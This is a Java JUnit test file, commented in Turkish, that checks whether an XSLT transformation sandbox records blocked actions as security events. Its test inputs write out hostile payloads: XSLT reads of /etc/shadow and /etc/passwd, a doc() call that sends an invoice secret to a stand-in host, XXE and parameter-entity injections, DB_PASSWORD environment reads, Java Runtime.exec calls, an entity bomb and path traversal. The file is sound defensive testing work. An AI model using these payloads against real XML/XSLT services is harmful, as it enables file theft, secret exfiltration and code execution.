package io.mersel.services.xslt.infrastructure;

import io.mersel.services.xslt.application.enums.TransformType;
import io.mersel.services.xslt.application.interfaces.DocumentTypeDetectionException;
import io.mersel.services.xslt.application.interfaces.IXsltTransformer.TransformException;
import io.mersel.services.xslt.application.models.TransformRequest;
import io.mersel.services.xslt.infrastructure.diagnostics.XsltMetrics;
import io.mersel.services.xslt.infrastructure.security.SecurityEvent;
import io.mersel.services.xslt.infrastructure.security.SecurityEventType;
import io.mersel.services.xslt.infrastructure.security.SecurityEvents;
import io.micrometer.core.instrument.simple.SimpleMeterRegistry;
import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.DisplayName;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.Arguments;
import org.junit.jupiter.params.provider.MethodSource;
import org.springframework.test.util.ReflectionTestUtils;

import java.io.ByteArrayInputStream;
import java.nio.charset.StandardCharsets;
import java.nio.file.Path;
import java.util.Base64;
import java.util.List;
import java.util.concurrent.CopyOnWriteArrayList;
import java.util.function.Consumer;
import java.util.stream.Stream;

import static io.mersel.services.xslt.infrastructure.security.SecurityEventType.*;
import static org.assertj.core.api.Assertions.assertThat;
import static org.assertj.core.api.Assertions.assertThatThrownBy;
import static org.junit.jupiter.params.provider.Arguments.arguments;
import static org.mockito.ArgumentMatchers.anyString;
import static org.mockito.Mockito.mock;
import static org.mockito.Mockito.when;

/**
 * Sandbox'ın her engeli, şablon hatayı gizlese ya da engel hata üretmese de olay olarak kaydedilir.
 */
@DisplayName("Sandbox güvenlik olayları")
class SandboxSecurityEventTest {

    private static final String TEMPLATE_PATH = "default_transformers/eInvoice_Base.xslt";

    private final List<SecurityEvent> events = new CopyOnWriteArrayList<>();
    private final Consumer<SecurityEvent> listener = events::add;

    @BeforeEach
    void listen() {
        SecurityEvents.addListener(listener);
    }

    @AfterEach
    void stopListening() {
        SecurityEvents.removeListener(listener);
    }

    static Stream<Arguments> blocked() {
        String tryRead = """
                <xsl:try><xsl:value-of select="unparsed-text('file:///etc/hosts')"/><xsl:catch/></xsl:try>""";
        return Stream.of(
                arguments("xsl:try ile gizlenen dosya okuma", body(tryRead), FILE_READ, "file:///etc/hosts"),
                arguments("unparsed-text-available", value("unparsed-text-available('file:///etc/shadow')"), FILE_READ, "file:///etc/shadow"),
                arguments("doc-available", value("doc-available('file:///etc/shadow')"), FILE_READ, "file:///etc/shadow"),
                arguments("json-doc", value("json-doc('file:///x.json')"), FILE_READ, "file:///x.json"),
                arguments("collection", value("count(collection('file:///etc'))"), FILE_READ, "file:///etc"),
                arguments("doc ile veri sızdırma", value("doc(concat('http://kotu.example/x?vkn=', /Invoice/Secret))"),
                        NETWORK_ACCESS, "http://kotu.example/x?vkn=…"),
                arguments("xsl:import göreli", sheet("", "<xsl:import href='ortak.xsl'/>", ""), UNRESOLVED_RESOURCE, "ortak.xsl"),
                arguments("xsl:include üst dizin", sheet("", "<xsl:include href='../../etc/passwd'/>", ""), FILE_READ, "../../etc/passwd"),
                arguments("environment-variable", value("environment-variable('DB_PASSWORD')"), ENVIRONMENT_READ, "DB_PASSWORD"),
                arguments("available-environment-variables", value("count(available-environment-variables())"),
                        ENVIRONMENT_READ, "bütün değişkenlerin adları"),
                arguments("xsl:evaluate içinde ortam", body("<xsl:evaluate xpath=\"'environment-variable(&quot;GIZLI&quot;)'\"/>"),
                        ENVIRONMENT_READ, "GIZLI"),
                arguments("system-property", value("system-property('user.home')"), JVM_PROPERTY_READ, "user.home"),
                arguments("use-when içinde system-property", body("<b xsl:use-when=\"system-property('os.name') = ''\">x</b>"),
                        JVM_PROPERTY_READ, "os.name"),
                arguments("Java çağrısı", body("<xsl:value-of select='rt:getRuntime()' xmlns:rt='java:java.lang.Runtime'/>"),
                        JAVA_CODE, "java:java.lang.Runtime::getRuntime()"),
                arguments("Xalan Java çağrısı", body("<xsl:value-of select='rt:exec(1)' xmlns:rt='http://xml.apache.org/xalan/java/java.lang.Runtime'/>"),
                        JAVA_CODE, "http://xml.apache.org/xalan/java/java.lang.Runtime::exec()"),
                arguments("collation ile sınıf yükleme", value("compare('a', 'b', 'http://saxon.sf.net/collation?class=java.util.Timer')"),
                        JAVA_CODE, "java.util.Timer"),
                arguments("transform()", value("transform(map{'stylesheet-location': 'x'})?output"), FORBIDDEN_FUNCTION, "transform()"),
                arguments("saxon:doc()", body("<xsl:value-of select=\"s:doc('file:///x')\" xmlns:s='http://saxon.sf.net/'/>"),
                        FORBIDDEN_FUNCTION, "saxon:doc()"),
                arguments("xsl:result-document", body("<xsl:result-document href='file:///tmp/x'>x</xsl:result-document>"),
                        FILE_WRITE, "xsl:result-document (şablonun 1. satırı)"),
                arguments("bilinmeyen DTD", "<!DOCTYPE a SYSTEM 'ozel.dtd'>" + body("x"), UNKNOWN_DTD, "ozel.dtd"),
                arguments("file: DTD", "<!DOCTYPE a SYSTEM 'file:///etc/passwd'>" + body("x"), XXE, "file:///etc/passwd"),
                arguments("parametre entity", "<!DOCTYPE a [<!ENTITY % p SYSTEM 'http://kotu.example/p.dtd'> %p;]>" + body("x"),
                        XXE, "http://kotu.example/p.dtd"),
                arguments("entity bombası", entityBomb() + body("&amp;e9;".replace("&amp;", "&")), ENTITY_BOMB, "JDK entity sınırı"),
                arguments("harici script", body("<script src='https://cdn.example/x.js?k=1'></script>"), EXTERNAL_SCRIPT, "https://cdn.example/x.js?k=…"),
                arguments("ağa çıkan script", body("<script>fetch('/x')</script>"), SCRIPT_API, "fetch API network call"),
                arguments("iframe", body("<iframe src='x'></iframe>"), ACTIVE_HTML, "<iframe>"),
                arguments("olay özelliği", body("<a onClick='x()'>a</a>"), ACTIVE_HTML, "onclick özelliği"),
                arguments("javascript: adresi", body("<a href='javascript:x()'>a</a>"), ACTIVE_HTML, "href=\"javascript:\" adresi"),
                arguments("meta refresh", body("<meta http-equiv='refresh' content='0'/>"), ACTIVE_HTML, "<meta http-equiv=\"refresh\">"));
    }

    @ParameterizedTest(name = "{0}")
    @MethodSource("blocked")
    @DisplayName("gönderilen şablondaki engel, türü ve hedefiyle kaydedilir")
    void blockedBehaviourIsRecorded(String name, String xslt, SecurityEventType type, String target) {
        try (var request = SecurityEvents.openRequest("1", "10.0.0.1", "POST /v1/transform")) {
            transform(xslt, "<Invoice><Secret>1234567890</Secret></Invoice>");
        }

        assertThat(events).singleElement().satisfies(event -> {
            assertThat(event.type()).isEqualTo(type);
            assertThat(event.target()).isEqualTo(target);
            assertThat(event.template().source()).isEqualTo("istekle gönderilen XSLT");
            assertThat(event.template().sha256()).isEqualTo(SecurityEvents.sha256(xslt.getBytes(StandardCharsets.UTF_8)));
        });
    }

    static Stream<Arguments> harmless() {
        return Stream.of(
                arguments("sıradan şablon", value("/Invoice/Secret")),
                arguments("xsl: özellikleri", value("system-property('xsl:version'), system-property('xsl:vendor')")),
                arguments("fonksiyon var mı sorgusu", value("function-available('transform'), function-available('environment-variable')")),
                arguments("standart XHTML DTD'si", "<!DOCTYPE a PUBLIC '-//W3C//DTD XHTML 1.0 Transitional//EN'"
                        + " 'http://www.w3.org/TR/xhtml1/DTD/xhtml1-transitional.dtd'>" + body("a&nbsp;b")),
                arguments("iç entity", "<!DOCTYPE a [<!ENTITY nbsp '&#160;'>]>" + body("a&nbsp;b")),
                arguments("standart collation", value("compare('a', 'b', 'http://www.w3.org/2005/xpath-functions/collation/html-ascii-case-insensitive')")),
                arguments("satır içi script", body("<script>document.title = 'x';</script>")),
                arguments("derlenmeyen şablon", value("yok-boyle-bir-fonksiyon()")),
                arguments("bozuk XML", "<xsl:stylesheet"));
    }

    @ParameterizedTest(name = "{0}")
    @MethodSource("harmless")
    @DisplayName("engellenmeyen kullanım olay üretmez")
    void harmlessUseIsNotRecorded(String name, String xslt) {
        transform(xslt, "<Invoice/>");

        assertThat(events).isEmpty();
    }

    @Test
    @DisplayName("belgedeki harici entity boş kalır ve kaydedilir")
    void externalEntityInDocument() {
        transform(value("/Invoice/a"), "<!DOCTYPE Invoice [<!ENTITY x SYSTEM 'file:///etc/passwd'>]><Invoice><a>&x;</a></Invoice>");

        assertThat(events).singleElement().satisfies(event -> {
            assertThat(event.type()).isEqualTo(XXE);
            assertThat(event.target()).isEqualTo("file:///etc/passwd");
        });
    }

    @Test
    @DisplayName("gömülü şablon kendi adıyla kaydedilir")
    void embeddedTemplate() throws Exception {
        String xslt = value("environment-variable('X')");
        String document = """
                <Invoice xmlns:cac="urn:oasis:names:specification:ubl:schema:xsd:CommonAggregateComponents-2"
                         xmlns:cbc="urn:oasis:names:specification:ubl:schema:xsd:CommonBasicComponents-2">
                  <cac:AdditionalDocumentReference><cac:Attachment>
                    <cbc:EmbeddedDocumentBinaryObject filename="a.xslt">%s</cbc:EmbeddedDocumentBinaryObject>
                  </cac:Attachment></cac:AdditionalDocumentReference>
                </Invoice>""".formatted(Base64.getEncoder().encodeToString(xslt.getBytes(StandardCharsets.UTF_8)));
        var request = request(null, document);
        request.setUseEmbeddedXslt(true);

        transformer(body("varsayılan")).transform(request);

        assertThat(events).singleElement().satisfies(event ->
                assertThat(event.template().source()).isEqualTo("belgeye gömülü XSLT"));
    }

    @Test
    @DisplayName("varsayılan şablonun derlenmesi ve çalışması dosya adıyla kaydedilir")
    void defaultTemplate() throws Exception {
        var transformer = transformer(body("<b xsl:use-when=\"system-property('os.name') = ''\"/>"
                + "<xsl:value-of select=\"environment-variable('X')\"/>"));
        transformer.transform(request(null, "<Invoice/>"));

        assertThat(events).extracting(SecurityEvent::type).containsExactly(JVM_PROPERTY_READ, ENVIRONMENT_READ);
        assertThat(events).allSatisfy(event -> {
            assertThat(event.template().source()).isEqualTo("varsayılan şablon " + TEMPLATE_PATH);
            assertThat(event.template().sha256()).isNull();
        });
    }

    @Test
    @DisplayName("/v1/validate: DOCTYPE düşük, harici entity yüksek seviye kaydedilir")
    void documentTypeDetection() {
        var detector = new DocumentTypeDetector();
        for (String document : List.of("<!DOCTYPE Invoice><Invoice/>",
                "<!DOCTYPE a [<!ENTITY % x PUBLIC \"-//A//B\" 'http://kotu.example/a'>]><a/>",
                "<bozuk")) {
            assertThatThrownBy(() -> detector.detect(document.getBytes(StandardCharsets.UTF_8)))
                    .isInstanceOf(DocumentTypeDetectionException.class);
        }

        assertThat(events).extracting(SecurityEvent::type).containsExactly(DOCTYPE_REJECTED, XXE);
        assertThat(events.getLast().target()).isEqualTo("http://kotu.example/a");
    }

    @Test
    @DisplayName("asset dizini dışına çıkan yol kaydedilir")
    void pathTraversal(@TempDir Path assets) {
        var manager = new AssetManager();
        ReflectionTestUtils.setField(manager, "externalDir", assets);

        assertThatThrownBy(() -> manager.writeAutoGenerated("schematron", "../../x", new byte[0]))
                .isInstanceOf(SecurityException.class);

        assertThat(events).singleElement().satisfies(event -> {
            assertThat(event.type()).isEqualTo(PATH_TRAVERSAL);
            assertThat(event.target()).isEqualTo("../../x");
        });
    }

    // ── Yardımcılar ────────────────────────────────────────────────

    private static String sheet(String namespaces, String top, String body) {
        return "<xsl:stylesheet version=\"3.0\" xmlns:xsl=\"http://www.w3.org/1999/XSL/Transform\" " + namespaces + ">" + top
                + "<xsl:template match=\"/\"><html><head></head><body>" + body + "</body></html></xsl:template></xsl:stylesheet>";
    }

    private static String body(String body) {
        return sheet("", "", body);
    }

    private static String value(String expression) {
        return body("<xsl:value-of select=\"" + expression + "\"/>");
    }

    private static String entityBomb() {
        var dtd = new StringBuilder("<!DOCTYPE a [<!ENTITY e0 'aaaaaaaaaa'>");
        for (int i = 1; i < 10; i++) {
            dtd.append("<!ENTITY e").append(i).append(" '").append(("&e" + (i - 1) + ";").repeat(10)).append("'>");
        }
        return dtd.append("]>").toString();
    }

    private static void transform(String xslt, String document) {
        try {
            transformer(body("varsayılan")).transform(request(xslt, document));
        } catch (TransformException e) {
            throw new AssertionError("Varsayılan şablona dönülmeliydi", e);
        }
    }

    private static TransformRequest request(String xslt, String document) {
        var request = new TransformRequest();
        request.setTransformType(TransformType.INVOICE);
        request.setDocument(document.getBytes(StandardCharsets.UTF_8));
        if (xslt != null) {
            request.setTransformer(xslt.getBytes(StandardCharsets.UTF_8));
        }
        return request;
    }

    private static SaxonXsltTransformer transformer(String defaultXslt) {
        var assetManager = mock(AssetManager.class);
        when(assetManager.assetExists(anyString()))
                .thenAnswer(invocation -> TEMPLATE_PATH.equals(invocation.getArgument(0)));
        try {
            when(assetManager.getAssetStream(TEMPLATE_PATH))
                    .thenAnswer(invocation -> new ByteArrayInputStream(defaultXslt.getBytes(StandardCharsets.UTF_8)));
        } catch (java.io.IOException e) {
            throw new IllegalStateException(e);
        }
        var transformer = new SaxonXsltTransformer(assetManager, new WatermarkService(assetManager), new HtmlSanitizer(),
                new EmbeddedXsltExtractor(), new XsltMetrics(new SimpleMeterRegistry()));
        transformer.reload();
        return transformer;
    }
}
